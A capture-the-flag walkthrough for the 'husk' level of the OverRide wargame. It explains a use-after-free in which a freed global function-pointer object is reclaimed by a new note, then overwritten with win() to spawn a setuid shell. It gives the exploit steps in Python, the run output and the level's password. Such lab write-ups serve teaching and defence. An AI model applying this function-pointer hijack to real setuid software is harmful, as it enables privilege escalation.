# OverRide - level08 (husk) Walkthrough

> 64-bit **use-after-free**: `reset` frees a global object without clearing the pointer, then a
> fresh allocation of the same size hands that chunk back as a "note" you can write — so the note
> and the global **alias** the same memory. Overwrite its function pointer with `win()`.
> **Result (level09 password): `zinkmuog9uq88r3az9cttpddqro8m49m`**

Where level03 poisoned the free-list and level06 forged a chunk, level08 is the *purest* UAF:
free-without-NULL + reclaim.

---

## 0. Goal

`husk` is setuid `flag08`; `main()` runs `setreuid(geteuid(), geteuid())`, so a shell is `flag08`:

```
$ cat /home/flag08/.pass
zinkmuog9uq88r3az9cttpddqro8m49m
```

Gift, as always:

```c
static void win(void) { system("/bin/sh"); }
...
printf("[HUSK] codec @ %p\n", (void *)win);    // win()'s runtime address
```

---

## 1. Recon

### 1-1. The object (`husk.c`)

```c
struct fmt_ops { void (*emit)(const char *); };   // just a function pointer -> 8 bytes -> 0x20 chunk
static struct fmt_ops *g_ops;                      // global, set up in main()
static char *notes[16];

cmd_format() : g_ops->emit("husk");                // the indirect call we hijack
```

`main()` does `g_ops = malloc(8); g_ops->emit = default_emit;`.

### 1-2. The commands

```c
cmd_reset()   : free(g_ops);                  // ★ g_ops is NOT set to NULL -> dangling
cmd_new(i)    : notes[i] = malloc(8);         // same 0x20 size class as g_ops
cmd_write(i)  : read(fd, notes[i], 8);        // write 8 bytes into notes[i]
```

### 1-3. The bug

`cmd_reset` frees `g_ops` but leaves the pointer pointing at the now-free chunk. That chunk goes to
tcache bin `0x20`. The next `malloc(8)` (`cmd_new`) is served from that bin and returns **the same
address**. So `notes[0]` and `g_ops` end up aliasing one chunk — and `cmd_write` lets us write it.

---

## 2. The exploit

```python
win = leak("codec @ ")

reset()             # free(g_ops): dangling pointer, chunk parked in tcache 0x20
new(0)              # notes[0] = malloc(8) -> SAME chunk -> notes[0] aliases g_ops
write(0, p64(win))  # writing notes[0] writes g_ops->emit = win
format()            # g_ops->emit("husk") == win() -> system("/bin/sh")
```

Four steps. No overflow, no leak beyond the printed `win`, no address arithmetic — tcache's LIFO
reuse does all the aiming for us.

(The `free` writes a mangled tcache `fd`/`key` into the chunk, clobbering `g_ops->emit`, but we
overwrite it anyway in `write`.)

---

## 3. Scripting gotcha (same family)

After sending `4` for `format`, `rd_long()`'s `read(fd, buf, 31)` can swallow `"4\n"` plus the
start of the shell command. A short `sleep` after `format` before feeding the shell avoids it.

---

## 4. Result

```
$ python3 exploit.py
[+] win() = 0x6200609a42c9
uid=1020(flag08) gid=1011(level08) groups=1011(level08),1001(levelgroup)
FLAG08:
zinkmuog9uq88r3az9cttpddqro8m49m
```

**level09 password: `zinkmuog9uq88r3az9cttpddqro8m49m`**  (verified: logs in as `level09`).

---

## 5. One-line summary (for review)

```
UAF: cmd_reset frees g_ops but never NULLs it
  └─ reset -> g_ops chunk (0x20) sits in tcache
      └─ new(0) -> notes[0] == g_ops   (tcache LIFO returns the freed chunk)
          └─ write(0, p64(win)) -> g_ops->emit = win
              └─ format -> g_ops->emit("husk") == win() -> system("/bin/sh")
                  └─ setreuid in main() => shell is flag08 => read /home/flag08/.pass
```

**Takeaways**
- `free(p)` without `p = NULL` is a textbook UAF; the danger is realised when a later allocation of
  the same size class **reclaims** the chunk and a stale pointer still treats it as live.
- Aliasing a *global* object with an attacker-writable *note* turns an 8-byte write into a function
  pointer overwrite — no overflow required.
- Same size class (here both `malloc(8)` → `0x20`) is what makes the reclaim land on the exact
  object.
